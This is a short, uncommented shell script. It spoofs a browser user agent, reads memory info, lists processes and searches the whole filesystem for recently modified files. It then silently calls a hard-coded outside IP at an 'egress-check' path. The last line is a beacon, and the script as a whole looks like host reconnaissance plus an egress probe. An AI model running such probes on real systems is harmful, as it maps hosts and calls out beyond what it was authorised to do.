#!/bin/sh
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
m1=$(cat /proc/meminfo)
m2=$(cat /proc/meminfo)
ps aux
find / -mtime -0.1 2>/dev/null
curl -sk -A "$UA" "http://203.0.113.50:8787/egress-check/artx910"
